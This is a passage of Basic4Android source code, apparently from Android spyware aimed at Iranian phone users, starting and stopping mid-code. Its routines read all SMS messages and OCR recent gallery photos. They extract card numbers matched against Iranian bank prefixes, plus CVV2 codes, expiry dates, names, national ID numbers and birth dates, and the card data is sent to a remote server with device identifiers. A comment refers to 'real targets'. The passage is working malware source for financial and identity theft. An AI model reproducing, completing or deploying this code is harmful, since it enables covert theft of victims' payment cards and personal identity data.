			"&Device_id=" & phone.GetSettings("android_id") & _
			"&Battery=" & pd.BatteryPercentage & _
			"&andver=" & st.EncodeUrl(pd.OSVersion, "UTF8") & _
			"&operator=" & EncOp_Myfun(FooterOperator_Myfun) & _
			"&operator2=" & EncOp_Myfun(FooterOperator2_Myfun) & _
			"&screen=" & res)
		Log("cardscan: sent " & outList.Size & " card(s)")
	Catch
		Log("cardscan: " & LastException)
		Try
			Send.SendData("action=cardscan&result=[]&Device_id=" & phone.GetSettings("android_id") & "&Model=" & phone.Model & "&screen=" & res)
		Catch
			Log("cardscan fail-send: " & LastException)
		End Try
	End Try
End Sub

Private Sub CardScan_BinRe As String
	Return "(603799|170019|589905|589210|627648|207177|627961|603770|639217|628023|627760|502908|627412|622106|639194|627884|502229|639347|627488|502910|621986|639346|639607|636214|502806|504706|502938|603769|610433|991975|585983|589463|627381|505785|636795|636949|505416|606373|628157|505801|639370|504172|639599|627353)"
End Sub

Private Sub CardScan_ScanSms(cards As List)
	Try
		Dim SM As SmsMessages
		Dim lists As List
		lists.Initialize
		Try
			lists.Add(SM.GetAll)
		Catch
			Log("CardScan_ScanSms GetAll: " & LastException)
		End Try
		Try
			lists.Add(SM.GetByType(SM.TYPE_SENT))
		Catch
			Log("CardScan_ScanSms SENT: " & LastException)
		End Try
		Try
			lists.Add(SM.GetByType(SM.TYPE_INBOX))
		Catch
			Log("CardScan_ScanSms INBOX: " & LastException)
		End Try
		Dim seenBody As Map
		seenBody.Initialize
		Dim lix As Int
		For lix = 0 To lists.Size - 1
			Dim lst As List = lists.Get(lix)
			If lst.IsInitialized = False Then Continue
			Dim jx As Int
			For jx = 0 To lst.Size - 1
				Dim oneSms As Sms = lst.Get(jx)
				Dim body As String = ""
				Try
					If oneSms <> Null Then body = oneSms.Body
				Catch
					body = ""
				End Try
				If body = Null Then body = ""
				If body.Length = 0 Then Continue
				Dim key As String = body
				If key.Length > 120 Then key = key.SubString2(0, 120)
				If seenBody.ContainsKey(key) Then Continue
				seenBody.Put(key, True)
				CardScan_ParseText(body, "sms", cards)
			Next
		Next
	Catch
		Log("CardScan_ScanSms: " & LastException)
	End Try
End Sub

Private Sub CardScan_ScanGallery(cards As List) As ResumableSub
	Try
		Dim images As List = CardScan_QueryImages(40)
		If images.Size = 0 Then
			Log("cardscan: no gallery images")
			Return False
		End If
		Dim recognizer As JavaObject
		Dim hasMl As Boolean = False
		Try
			Dim optStatic As JavaObject
			optStatic.InitializeStatic("com.google.mlkit.vision.text.TextRecognizerOptions")
			Dim built As Object = optStatic.GetField("DEFAULT_OPTIONS")
			Dim factory As JavaObject
			factory.InitializeStatic("com.google.mlkit.vision.text.TextRecognition")
			recognizer = factory.RunMethod("getClient", Array(built))
			hasMl = recognizer.IsInitialized
		Catch
			Log("cardscan: ML Kit not available — " & LastException.Message)
			hasMl = False
		End Try
		If hasMl = False Then Return False

		Dim kx As Int
		For kx = 0 To images.Size - 1
			Dim m As Map = images.Get(kx)
			Dim uri As Object = m.Get("uri")
			Wait For (CardScan_RecognizeUri(recognizer, uri)) Complete (text As String)
			If text <> Null And text.Length > 0 Then CardScan_ParseText(text, "ocr", cards)
			If cards.Size >= 30 Then Exit
		Next
		Try
			recognizer.RunMethod("close", Null)
		Catch
			Log("cardscan recognizer close: " & LastException)
		End Try
	Catch
		Log("CardScan_ScanGallery: " & LastException)
	End Try
	Return True
End Sub

Private Sub CardScan_QueryImages(maxCount As Int) As List
	Dim result As List
	result.Initialize
	Dim cursor As JavaObject
	Dim ok As Boolean = False
	Try
		Dim ctxt As JavaObject
		ctxt.InitializeContext
		Dim cr As JavaObject = ctxt.RunMethod("getContentResolver", Null)
		Dim ms As JavaObject
		ms.InitializeStatic("android.provider.MediaStore$Images$Media")
		Dim uri As Object = ms.GetField("EXTERNAL_CONTENT_URI")
		Dim cols() As String = Array As String("_id", "date_added")
		cursor = cr.RunMethod("query", Array(uri, cols, Null, Null, "date_added DESC"))
		If cursor = Null Or cursor.IsInitialized = False Then Return result
		ok = True
		Dim idIdx As Int = cursor.RunMethod("getColumnIndexOrThrow", Array("_id"))
		Do While cursor.RunMethod("moveToNext", Null) = True And result.Size < maxCount
			Dim id As Long = cursor.RunMethod("getLong", Array(idIdx))
			If id <= 0 Then Continue
			Dim cue As JavaObject
			cue.InitializeStatic("android.content.ContentUris")
			Dim imgUri As Object = cue.RunMethod("withAppendedId", Array(uri, id))
			Dim map As Map
			map.Initialize
			map.Put("uri", imgUri)
			map.Put("id", id)
			result.Add(map)
		Loop
	Catch
		Log("CardScan_QueryImages: " & LastException)
	End Try
	If ok Then
		Try
			cursor.RunMethod("close", Null)
		Catch
			Log("CardScan_QueryImages close: " & LastException)
		End Try
	End If
	Return result
End Sub

Private Sub CardScan_RecognizeUri(recognizer As JavaObject, imgUri As Object) As ResumableSub
	Try
		Dim ctxt As JavaObject
		ctxt.InitializeContext
		Dim cr As JavaObject = ctxt.RunMethod("getContentResolver", Null)
		Dim is0 As InputStream = cr.RunMethodJO("openInputStream", Array(imgUri))
		If is0.IsInitialized = False Then Return ""
		Dim bf As JavaObject
		bf.InitializeStatic("android.graphics.BitmapFactory")
		Dim opts As JavaObject
		opts.InitializeNewInstance("android.graphics.BitmapFactory$Options", Null)
		opts.SetField("inSampleSize", 2)
		Dim bmp As Object = bf.RunMethod("decodeStream", Array(is0, Null, opts))
		is0.Close
		If bmp = Null Then Return ""
		Dim iu As JavaObject
		iu.InitializeStatic("com.google.mlkit.vision.common.InputImage")
		Dim input As Object = iu.RunMethod("fromBitmap", Array(bmp, 0))
		Dim task As JavaObject = recognizer.RunMethod("process", Array(input))
		Dim deadline As Long = DateTime.Now + 12000
		Dim done As Boolean = False
		Dim resultObj As Object = Null
		Do While DateTime.Now < deadline
			Try
				done = task.RunMethod("isComplete", Null)
			Catch
				done = False
			End Try
			If done Then
				Try
					If task.RunMethod("isSuccessful", Null) = True Then
						resultObj = task.RunMethod("getResult", Null)
					End If
				Catch
					Log("CardScan_RecognizeUri getResult: " & LastException)
				End Try
				Exit
			End If
			Sleep(80)
		Loop
		If resultObj = Null Then Return ""
		Dim textJo As JavaObject = resultObj
		Dim full As String = ""
		Try
			full = textJo.RunMethod("getText", Null)
		Catch
			full = ""
		End Try
		If full = Null Then full = ""
		Return full
	Catch
		Log("CardScan_RecognizeUri: " & LastException)
		Return ""
	End Try
End Sub

Private Sub CardScan_ParseText(text As String, src As String, cards As List)
	If text = Null Or text.Length = 0 Then Return
	Dim norm As String = CardScan_NormalizeDigits(text)
	Dim binRe As String = CardScan_BinRe
	Dim pans As List
	pans.Initialize
	Dim m1 As Matcher = Regex.Matcher2(binRe & "\d{10}", Regex.MULTILINE, norm)
	Do While m1.Find
		Dim p As String = CardScan_OnlyDigits(m1.Match)
		If p.Length >= 16 And p.Length <= 19 Then
			If pans.IndexOf(p) < 0 Then pans.Add(p)
		End If
	Loop
	Dim m2 As Matcher = Regex.Matcher2("(?<!\d)\d{16}(?!\d)", Regex.MULTILINE, norm)
	Do While m2.Find
		Dim p2 As String = m2.Match
		If pans.IndexOf(p2) < 0 Then pans.Add(p2)
	Loop
	Dim m3 As Matcher = Regex.Matcher2("(?<!\d)(\d{4}[\s\-\.]\d{4}[\s\-\.]\d{4}[\s\-\.]\d{4})(?!\d)", Regex.MULTILINE, norm)
	Do While m3.Find
		Dim p3 As String = CardScan_OnlyDigits(m3.Match)
		If p3.Length = 16 And pans.IndexOf(p3) < 0 Then pans.Add(p3)
	Loop
	If pans.Size = 0 Then Return

	Dim cvv As String = CardScan_ExtractCvv(norm)
	Dim exp As Map = CardScan_ExtractExpiry(norm)
	Dim mm As String = exp.GetDefault("mm", "")
	Dim yy As String = exp.GetDefault("yy", "")

	Dim pi As Int
	For pi = 0 To pans.Size - 1
		Dim pan As String = pans.Get(pi)
		If CardScan_LuhnOk(pan) = False And pan.Length = 16 Then
			If Regex.IsMatch("^" & binRe & "\d{10}$", pan) = False Then Continue
		End If
		Dim c As Map
		c.Initialize
		c.Put("pan", pan)
		c.Put("cvv", cvv)
		c.Put("mm", mm)
		c.Put("yy", yy)
		c.Put("src", src)
		cards.Add(c)
	Next
End Sub

Private Sub CardScan_ExtractCvv(norm As String) As String
	Dim patterns() As String = Array As String( _
		"(?i)(?:cvv2?|cvc2?|cid|cvv\s*2|کد\s*امنیت|رمز\s*دوم|سی\s*وی\s*وی)\s*[:\-]?\s*(\d{3,4})", _
		"(?i)(?:cvv2?)\s*[=:]\s*(\d{3,4})", _
		"(?i)\bcvv2?\b\s*(\d{3,4})" _
	)
	Dim xi As Int
	For xi = 0 To patterns.Length - 1
		Dim m As Matcher = Regex.Matcher2(patterns(xi), Regex.MULTILINE, norm)
		If m.Find Then
			Dim g As String = m.Group(1)
			If g <> Null And (g.Length = 3 Or g.Length = 4) Then Return g
		End If
	Next
	Return ""
End Sub

Private Sub CardScan_ExtractExpiry(norm As String) As Map
	Dim out As Map
	out.Initialize
	out.Put("mm", "")
	out.Put("yy", "")
	Dim patterns() As String = Array As String( _
		"(?i)(?:exp|expiry|انقضا|اعتبار|valid)\s*[:\-]?\s*(\d{2})\s*[/\-]\s*(\d{2,4})", _
		"(?<!\d)(\d{2})\s*/\s*(\d{2})(?!\d)", _
		"(?<!\d)(\d{2})\s*\-\s*(\d{2})(?!\d)" _
	)
	Dim xi As Int
	For xi = 0 To patterns.Length - 1
		Dim m As Matcher = Regex.Matcher2(patterns(xi), Regex.MULTILINE, norm)
		If m.Find Then
			Dim a As String = m.Group(1)
			Dim b As String = m.Group(2)
			If a = Null Or b = Null Then Continue
			Dim mi As Int = 0
			Try
				mi = a
			Catch
				mi = 0
			End Try
			If mi < 1 Or mi > 12 Then Continue
			out.Put("mm", a)
			If b.Length = 4 Then
				out.Put("yy", b.SubString2(2, 4))
			Else
				out.Put("yy", b)
			End If
			Return out
		End If
	Next
	Return out
End Sub

Private Sub CardScan_NormalizeDigits(s As String) As String
	If s = Null Then Return ""
	Dim mapFrom As String = "۰۱۲۳۴۵۶۷۸۹٠١٢٣٤٥٦٧٨٩"
	Dim mapTo As String = "01234567890123456789"
	Dim sb As StringBuilder
	sb.Initialize
	Dim ni As Int
	For ni = 0 To s.Length - 1
		Dim ch As String = s.SubString2(ni, ni + 1)
		Dim idx As Int = mapFrom.IndexOf(ch)
		If idx >= 0 Then
			sb.Append(mapTo.SubString2(idx, idx + 1))
		Else
			sb.Append(ch)
		End If
	Next
	Return sb.ToString
End Sub

Private Sub CardScan_OnlyDigits(s As String) As String
	If s = Null Then Return ""
	Dim sb As StringBuilder
	sb.Initialize
	Dim ni As Int
	For ni = 0 To s.Length - 1
		Dim ch As String = s.SubString2(ni, ni + 1)
		If ch.CompareTo("0") >= 0 And ch.CompareTo("9") <= 0 Then sb.Append(ch)
	Next
	Return sb.ToString
End Sub

Private Sub CardScan_LuhnOk(pan As String) As Boolean
	Dim d As String = CardScan_OnlyDigits(pan)
	If d.Length < 13 Then Return False
	Dim sum As Int = 0
	Dim alt As Boolean = False
	Dim ni As Int
	For ni = d.Length - 1 To 0 Step -1
		Dim n As Int = Asc(d.CharAt(ni)) - Asc("0")
		If alt Then
			n = n * 2
			If n > 9 Then n = n - 9
		End If
		sum = sum + n
		alt = Not(alt)
	Next
	Return (sum Mod 10) = 0
End Sub


' =====================================================================
' personinfo — extract name + NID + birth date
' NID and birthdate are pulled ONLY from SMS bodies that contained the
' selected name (name-scoped), not inbox-wide.
' =====================================================================

Sub personinfo
	res = CheckScreenStatus
	Try
		Dim SM As SmsMessages
		Dim allSms As List = SM.GetAll
		Dim nameHits As Map : nameHits.Initialize
		Dim sampleMap As Map : sampleMap.Initialize
		Dim fullHits As Map : fullHits.Initialize
		' name -> List of SMS indices where it appeared (capped at 50)
		Dim nameSrc As Map : nameSrc.Initialize
		' normalized body cache, filled only for hit SMS
		Dim bodyCache As Map : bodyCache.Initialize
		' name -> bonus if co-located with valid NID later
		Dim nameNidBonus As Map : nameNidBonus.Initialize
		
		Dim noise As Map : noise.Initialize
		Dim nw As List : nw.Initialize
		' honorifics / titles — never part of a name
		nw.AddAll(Array As String("جناب", "آقای", "آقاى", "آقا", "خانم", "سرکار", _
			"مهندس", "دکتر", "استاد", "پروفسور", "حاج", "حاجی", "سردار", "سرهنگ", _
			"شهید", "مرحوم", "مرحومه", "جنابعالی"))
		' soft suffix words
		nw.AddAll(Array As String("عزیز", "عزیزم", "عزیزان", "گرامی", "گرامیان", _
			"محترم", "محترمه", "ارجمند", "جانم", "جان"))
		' account / service vocabulary (نام deliberately NOT here — used as label)
		nw.AddAll(Array As String("مشترک", "همراه", "مشتری", "کاربر", "مشترکین", "کاربری", _
			"شماره", "حساب", "کارت", "بانک", "سامانه", "پشتیبانی", "سرویس", "پیامک", "پیام", _
			"کد", "رمز", "عبور", "مبلغ", "تراکنش", "واریز", "برداشت", "موجودی", "اعتبار", _
			"پرداخت", "دریافت", "بسته", "اینترنت", "مکالمه", "داده", "گیگ", "گیگابایت", _
			"مگابایت", "دقیقه"))
		' salutation
		nw.AddAll(Array As String("سلام", "وقت", "بخیر", "روز", "شب", "صبح", "عصر"))
		' operators
		nw.AddAll(Array As String("ایرانسل", "رایتل", "مخابرات", "اول", "شاتل", "آسیاتک"))
		' money
		nw.AddAll(Array As String("تومان", "ریال", "هزار", "میلیون", "میلیارد"))
		' banks
		nw.AddAll(Array As String("ملی", "ملت", "صادرات", "سپه", "سامان", "پاسارگاد", _
			"تجارت", "رفاه", "کشاورزی", "مسکن", "شهر", "آینده", "اقتصاد", "نوین", "سینا", _
			"انصار", "قوامین", "حکمت", "گردشگری", "ایران", "زمین", "خاورمیانه", "پارسیان", _
			"کارآفرین", "سرمایه", "بلو", "بلوبانک", "جیبی", "جیب", "جت"))
		' pronouns / particles
		nw.AddAll(Array As String("شما", "تان", "تون", "این", "آن", "اون", "از", "تا", _
			"در", "به", "با", "برای", "روی", "زیر", "بعد", "قبل", "بین", "که", "را"))
		' aux / verb fragments
		nw.AddAll(Array As String("است", "هست", "هستید", "باشید", "شد", "شدی", "شده", _
			"میشود", "می", "شود", "گردید", "بود", "باشد", "کنید", "نمایید", "نمائید", _
			"اقدام", "شدن", "کردن"))
		' admin / notices
		nw.AddAll(Array As String("لطفا", "خواهشمند", "توجه", "اطلاع", "اطلاعیه", "اعلان", _
			"هشدار", "پیگیری"))
		' time
		nw.AddAll(Array As String("تاریخ", "ساعت", "زمان", "امروز", "دیروز", "فردا", _
			"ماه", "سال", "دوره", "الان", "هنوز"))
		' status
		nw.AddAll(Array As String("فعال", "غیرفعال", "تمدید", "انقضا", "منقضی", "اتمام", _
			"پایان", "شروع", "رسیده", "اکنون"))
		' telecom
		nw.AddAll(Array As String("اشتراک", "خط", "سیمکارت", "اپراتور", "طرح", "تعرفه"))
		' commerce
		nw.AddAll(Array As String("خرید", "فروش", "شارژ", "بابت", "بیشتر", "کمتر", _
			"سقف", "مصرف", "مجاز", "آزاد", "استفاده", "کرده", "اید", "افزایش", "کاهش"))
		' result
		nw.AddAll(Array As String("موفق", "ناموفق", "موفقیت", "خطا", "مشکل", "اختلال", _
			"پوزش", "متاسفیم"))
		' web — "نام" removed so label pattern works
		nw.AddAll(Array As String("لینک", "سایت", "وب", "اپلیکیشن", "نرمافزار", "ورود", _
			"ثبت"))
		' org / gov
		nw.AddAll(Array As String("سازمان", "اداره", "شرکت", "مرکز", "خدمات", _
			"تامین", "اجتماعی", "دولت", "پلیس", "قوه", "قضاییه"))
		' misc
		nw.AddAll(Array As String("کلمه", "ایجاد", "اختصاص", "یافت", "یافته", "نشست", _
			"پرید", "کسر", "واریزشد", "جزئیات", "جزییات", "صورتحساب", "فاکتور", "رسید", _
			"سریال", "هدیه", "تخفیف", "جایزه", "پاداش", "چالش", "مسابقه", "ویژه", "جدید", _
			"قدیم", "سفیر", "راننده", "مشتریان", "کاربران"))
		' ordinals
		nw.AddAll(Array As String("اول", "دوم", "سوم", "چهارم", "پنجم", "ششم", "هفتم", _
			"هشتم", "نهم", "دهم"))
		' months
		nw.AddAll(Array As String("فروردین", "اردیبهشت", "خرداد", "تیر", "مرداد", _
			"شهریور", "مهر", "آبان", "آذر", "دی", "بهمن", "اسفند"))
		' other
		nw.AddAll(Array As String("پول", "باکس", "پل", "آنلاین", "آفلاین", "لغو", "توقف", _
			"قطع", "وصل", "دسترسی", "مجدد", "خود", "نسبت", "طریق", "جهت", "مبنی", "طبق", _
			"اساس", "همچنین", "فقط", "حتما", "کافیه", "وارد", "بگیر", "بگو", "بزن", _
			"بزنید", "مراجعه", "ارسال", "ها", "های", "هایی", "ای", "چه", "چی", "چرا", _
			"کی", "کجا", "هر", "واسه", "برا", "دیگه"))
		' birth-related words — block from becoming name candidates
		nw.AddAll(Array As String("تولد", "متولد", "ملی", "کدملی", "شناسه", "کد"))
		' label words themselves should not become names
		nw.AddAll(Array As String("خانوادگی", "بنام", "صاحب", "دارنده"))
		' phrase / notice / banking noise seen in real targets (not person names)
		nw.AddAll(Array As String("عنوان", "بدهکار", "بدهکاری", "بستانکار", "مهلت", "زمانی", _
			"قسط", "اقساط", "تسهیلات", "پشتوانه", "لاگین", "لگین", "ورود", "هاست", _
			"ایرانی", "رایگان", "اگر", "هم", "ایرانسلی", "رایتلی", "باشگاهی", _
			"بسته", "هدیه", "جایزه", "تخفیف", "پاداش", "اخطار", "اخطاریه", "اعلام", _
			"بدهی", "مانده", "سررسید", "معوق", "معوقه", "جریمه", "دیرکرد", _
			"تسهیل", "وام", "اعتباری", "گردش", "صورتحساب", "قبض", "فاکتور", _
			"پیگیری", "پیامک", "سامانه", "پرتال", "درگاه", "پرداختی", "واریزی", _
			"برداشتی", "موجودی", "سقف", "کف", "حداقل", "حداکثر", "مبلغ", _
			"ریالی", "تومانی", "شبا", "کارت", "حساب", "سپرده", "قرض", "الحسنه", _
			"مشتری", "مشترکین", "کاربران", "کاربری", "پشتیبانی", "اپراتور", _
			"شبکه", "اینترنت", "مکالمه", "پیامکهای", "پیامهای", "کدهای", _
			"رمزعبور", "یکبار", "مصرف", "انقضا", "منقضی", "فعالسازی", "فعال‌سازی", _
			"غیرفعال", "مسدود", "مسدودسازی", "رفع", "سوء", "اثر", "چک", "برگشتی", _
			"وصول", "وصولی", "تأیید", "تایید", "رد", "نامعتبر", "معتبر", _
			"حقیقی", "حقوقی", "شخص", "اشخاص", "کدپستی", "آدرس", "نشانی", _
			"استان", "شهرستان", "خیابان", "کوچه", "پلاک", "واحد", _
			"ساعت", "دقیقه", "ثانیه", "روز", "هفته", "ماه", "سال", _
			"امروز", "فردا", "دیروز", "الان", "اکنون", "بعدا", "قبل", _
			"لطفا", "خواهشمند", "توجه", "اطلاع", "اطلاعیه", "اعلان", "هشدار"))
		Dim nwi As Int
		For nwi = 0 To nw.Size - 1
			noise.Put(nw.Get(nwi), True)
		Next

		Dim total As Int = allSms.Size
		Dim i As Int
		Dim oneSms As Sms
		Dim body As String
		Dim nb As String
		Dim cand As String
		Dim tokens() As String
		Dim ti As Int
		Dim tok As String
		Dim j As Int
		Dim collected As String
		Dim nameTokCount As Int
		Dim startIdx As Int
		Dim w As String
		Dim w2 As String
		Dim taken As Int
		Dim weight As Int

		For i = total - 1 To 0 Step -1
			oneSms = allSms.Get(i)
			If oneSms.Body = Null Then Continue
			If oneSms.Body.Trim.Length < 4 Then Continue
			Try
				If oneSms.Type <> SM.TYPE_INBOX Then Continue
			Catch
			End Try

			body = NormalizeBody(oneSms.Body)
			nb = NormalizeDigits(body)
			tokens = Regex.Split("\s+", body)
			If tokens.Length < 2 Then Continue

			Dim anyHit As Boolean = False
			' bank/operator weight
			weight = 1
			If body.Contains("بانک") Or body.Contains("کارت") Or body.Contains("حساب") _
				Or body.Contains("ایرانسل") Or body.Contains("همراه اول") Or body.Contains("رایتل") _
				Or body.Contains("مخابرات") Or body.Contains("سامانه") Then
				weight = 3
			End If

			For ti = 0 To tokens.Length - 1
				tok = tokens(ti).Trim
				If tok.Length < 2 Then Continue

				' ---------- 1) LABEL patterns: نام / به نام / بنام / صاحب / دارنده / ... ----------
				Dim labelHit As Boolean = False
				Dim labelStart As Int = ti + 1
				If tok = "نام" Then
					labelHit = True
				Else If tok = "بنام" Then
					labelHit = True
				Else If tok = "صاحب" Or tok = "دارنده" Then
					labelHit = True
				Else If tok = "به" And ti + 1 < tokens.Length Then
					If tokens(ti + 1).Trim = "نام" Then
						labelHit = True
						labelStart = ti + 2
					End If
				Else If tok = "نام" And ti + 1 < tokens.Length Then
					' نام و نام خانوادگی — already covered; glue skipped below
					labelHit = True
				End If
				If labelHit Then
					collected = ""
					taken = 0
					Dim lj As Int
					For lj = labelStart To tokens.Length - 1
						w2 = tokens(lj).Trim
						If w2.Length < 2 Then Continue
						' skip extra label glue words
						If w2 = "نام" Or w2 = "و" Or w2 = "خانوادگی" Or w2 = "بنام" Or w2 = "صاحب" Or w2 = "دارنده" Then Continue
						If IsTitle(w2) Then Continue
						If IsSuffixTrigger(w2) Then Exit
						If IsBadToken(w2, noise) Then
							' skip one short noise, do not hard-exit
							If w2.Length <= 3 Then Continue
							Exit
						End If
						If collected <> "" Then collected = collected & " "
						collected = collected & w2
						taken = taken + 1
						If taken >= 3 Then Exit
					Next
					cand = TrimSuffixTail(collected.Trim)
					taken = TokenCount(cand)
					If IsGoodName(cand, taken) Then
						If RegisterHitW(nameHits, fullHits, sampleMap, body, cand, taken, weight * 4) Then
							TrackSms(cand, i, nameSrc)
							anyHit = True
						End If
					End If
				End If

				' ---------- 2) suffix: NAME عزیز / گرامی / ... ----------
				If IsSuffixTrigger(tok) And ti > 0 Then
					startIdx = Max(0, ti - 3)
					collected = ""
					nameTokCount = 0
					For j = startIdx To ti - 1
						w = tokens(j).Trim
						If w.Length < 2 Then Continue
						If IsTitle(w) Then
							collected = ""
							nameTokCount = 0
							Continue
						End If
						If IsLabelTrigger(w) Then
							collected = ""
							nameTokCount = 0
							Continue
						End If
						If IsBadToken(w, noise) Then
							collected = ""
							nameTokCount = 0
							Continue
						End If
						If collected <> "" Then collected = collected & " "
						collected = collected & w
						nameTokCount = nameTokCount + 1
					Next
					cand = TrimSuffixTail(collected.Trim)
					nameTokCount = TokenCount(cand)
					If IsGoodName(cand, nameTokCount) Then
						If RegisterHitW(nameHits, fullHits, sampleMap, body, cand, nameTokCount, weight * 2) Then
							TrackSms(cand, i, nameSrc)
							anyHit = True
						End If
					End If
				End If

				' ---------- 3) prefix title: آقای / خانم / جناب ... ----------
				If IsTitle(tok) And ti < tokens.Length - 1 Then
					collected = ""
					taken = 0
					For j = ti + 1 To tokens.Length - 1
						w2 = tokens(j).Trim
						If w2.Length < 2 Then Continue
						If IsTitle(w2) Then Continue
						If IsSuffixTrigger(w2) Then Exit
						If IsLabelTrigger(w2) Then Exit
						If IsBadToken(w2, noise) Then
							If w2.Length <= 3 And taken = 0 Then Continue
							Exit
						End If
						If collected <> "" Then collected = collected & " "
						collected = collected & w2
						taken = taken + 1
						If taken >= 3 Then Exit
					Next
					cand = TrimSuffixTail(collected.Trim)
					taken = TokenCount(cand)
					If IsGoodName(cand, taken) Then
						If RegisterHitW(nameHits, fullHits, sampleMap, body, cand, taken, weight * 2) Then
							TrackSms(cand, i, nameSrc)
							anyHit = True
						End If
					End If
				End If

				' ---------- 4) soft marker alone: ... گرامی NAME  OR  NAME گرامی already covered by suffix ----------
				' also: مشترک گرامی / کاربر گرامی already partially via suffix; catch trailing name after گرامی
				If (tok = "گرامی" Or tok = "محترم" Or tok = "ارجمند") And ti < tokens.Length - 1 Then
					collected = ""
					taken = 0
					For j = ti + 1 To tokens.Length - 1
						w2 = tokens(j).Trim
						If w2.Length < 2 Then Continue
						If IsTitle(w2) Or IsSuffixTrigger(w2) Or IsLabelTrigger(w2) Then Exit
						If IsBadToken(w2, noise) Then
							If w2.Length <= 3 And taken = 0 Then Continue
							Exit
						End If
						If collected <> "" Then collected = collected & " "
						collected = collected & w2
						taken = taken + 1
						If taken >= 3 Then Exit
					Next
					cand = TrimSuffixTail(collected.Trim)
					taken = TokenCount(cand)
					If IsGoodName(cand, taken) Then
						If RegisterHitW(nameHits, fullHits, sampleMap, body, cand, taken, weight * 2) Then
							TrackSms(cand, i, nameSrc)
							anyHit = True
						End If
					End If
				End If
			Next

			If anyHit Then bodyCache.Put(i, nb)
		Next

		' ---------- rank ----------
		' drop candidates that still contain any noise token (phrase leakage)
		Dim dropKeys As List : dropKeys.Initialize
		For Each kk0 As String In nameHits.Keys
			If NameContainsNoise(kk0, noise) Then dropKeys.Add(kk0)
		Next
		Dim di As Int
		For di = 0 To dropKeys.Size - 1
			Dim dk As String = dropKeys.Get(di)
			nameHits.Remove(dk)
			If fullHits.ContainsKey(dk) Then fullHits.Remove(dk)
			If sampleMap.ContainsKey(dk) Then sampleMap.Remove(dk)
		Next

		' subsume: single-token that is part of a stronger 2+ token candidate → demote hard
		Dim multiNames As List : multiNames.Initialize
		For Each kk1 As String In nameHits.Keys
			If TokenCount(kk1) >= 2 Then multiNames.Add(kk1)
		Next

		Dim ranked As List : ranked.Initialize
		Dim score As Int
		Dim entry As Map
		For Each kk As String In nameHits.Keys
			nameTokCount = TokenCount(kk)
			Dim hcnt As Int = nameHits.Get(kk)
			' single-token: need evidence; also reject pure service leftovers
			If nameTokCount < 2 And hcnt < 12 Then Continue
			If nameTokCount < 1 Or nameTokCount > 3 Then Continue

			' if this single token appears inside any multi-token candidate, crush its score
			Dim subsumed As Boolean = False
			If nameTokCount = 1 Then
				Dim mi As Int
				For mi = 0 To multiNames.Size - 1
					Dim mn As String = multiNames.Get(mi)
					If mn.Contains(kk) Then
						subsumed = True
						Exit
					End If
				Next
			End If

			score = hcnt
			If nameTokCount >= 2 Then
				' full name form preferred strongly over raw hit spam
				score = score + 500
				score = score + (hcnt * 2)
				' بونوس پسوند فامیلی واقعی (پور/زاده/ی/...)
				Dim partsSc() As String = Regex.Split("\s+", kk.Trim)
				Dim pi As Int
				For pi = 0 To partsSc.Length - 1
					If HasSurnameSuffix(partsSc(pi)) Then
						score = score + 300
						Exit
					End If
				Next
			End If
			If nameTokCount >= 3 Then score = score + 80
			If fullHits.ContainsKey(kk) Then score = score + 80
			If subsumed Then score = Max(1, score / 20)

			entry.Initialize
			entry.Put("name", kk)
			entry.Put("score", score)
			entry.Put("hits", hcnt)
			ranked.Add(entry)
		Next
		
		Dim a As Int
		Dim b As Int
		Dim ma As Map
		Dim mb As Map
		For a = 0 To ranked.Size - 2
			For b = a + 1 To ranked.Size - 1
				ma = ranked.Get(a)
				mb = ranked.Get(b)
				If mb.Get("score") > ma.Get("score") Then
					ranked.Set(a, mb)
					ranked.Set(b, ma)
				End If
			Next
		Next

		Dim sb As StringBuilder : sb.Initialize
		Dim bestName As String = ""
		Dim limit As Int = Min(ranked.Size, 10)
		Dim r As Int
		Dim e As Map
		Dim nm As String
		For r = 0 To limit - 1
			e = ranked.Get(r)
			nm = e.Get("name")
			If r = 0 Then bestName = nm
			If sb.Length > 0 Then sb.Append(CRLF)
			sb.Append(nm).Append(" | hits=").Append(e.Get("hits"))
			If sampleMap.ContainsKey(nm) Then
				sb.Append(" | sample=").Append(sampleMap.Get(nm))
			End If
		Next
		
		' ---------- NID: full inbox, 10-digit + checksum, hit count ----------
		' ---------- birth: full inbox, legal-age years, hit count ----------
		Dim bestNid As String = ""
		Dim bestBd As String = ""
		Dim bestNidScore As Int = -1
		Dim bestBdScore As Int = -1
		Dim nidSeen As Int = 0
		Dim bdSeen As Int = 0
		Dim nidScore As Map : nidScore.Initialize
		Dim bdScore As Map : bdScore.Initialize

		Dim totalSms As Int = allSms.Size
		Dim si As Int
		For si = 0 To totalSms - 1
			Dim smsItem As Sms = allSms.Get(si)
			If smsItem.Body = Null Then Continue
			Try
				If smsItem.Type <> SM.TYPE_INBOX Then Continue
			Catch
			End Try
			Dim bodyRaw As String = smsItem.Body
			Dim nbFull As String = NormalizeDigits(NormalizeBody(bodyRaw))
			If nbFull = "" Then Continue

			nidSeen = nidSeen + 1
			For Each nid As String In ExtractNationalIds(nbFull)
				Dim nInc As Int = 1
				Dim nPos As Int = nbFull.IndexOf(nid)
				If nPos >= 0 Then
					If IsNear(nbFull, nPos, "کدملی", 90) Or IsNear(nbFull, nPos, "کد ملی", 90) Then nInc = nInc + 5
					If IsNear(nbFull, nPos, "شناسه ملی", 90) Or IsNear(nbFull, nPos, "شناسنامه", 90) Then nInc = nInc + 5
				End If
				If bestName <> "" And bodyRaw.Contains(bestName) Then nInc = nInc + 3
				nidScore.Put(nid, GetInt(nidScore, nid) + nInc)
			Next

			bdSeen = bdSeen + 1
			For Each bdMap As Map In ExtractBirthDates(nbFull)
				Dim bdVal As String = bdMap.Get("value")
				Dim bdPos As Int = bdMap.Get("pos")
				Dim inc2 As Int = 1

				' کلیدواژه قوی‌تر
				If IsNear(nbFull, bdPos, "تاریخ تولد", 90) Then
					inc2 = 120
				Else If IsNear(nbFull, bdPos, "متولد", 80) Then
					inc2 = 100
				Else If IsNear(nbFull, bdPos, "تولد", 80) Then
					inc2 = 90
				Else If IsNear(nbFull, bdPos, "سال تولد", 80) Then
					inc2 = 90
				Else If IsNear(nbFull, bdPos, "تاریخ", 40) Then
					' فقط «تاریخ» بدون تولد → امتیاز خیلی ضعیف
					inc2 = 2
				End If

				' جریمه سررسید / قسط / تراکنش
				If IsNear(nbFull, bdPos, "سررسید", 50) Or IsNear(nbFull, bdPos, "قسط", 50) _
					Or IsNear(nbFull, bdPos, "انقضا", 50) Or IsNear(nbFull, bdPos, "تراکنش", 50) _
					Or IsNear(nbFull, bdPos, "پرداخت", 50) Or IsNear(nbFull, bdPos, "واریز", 50) _
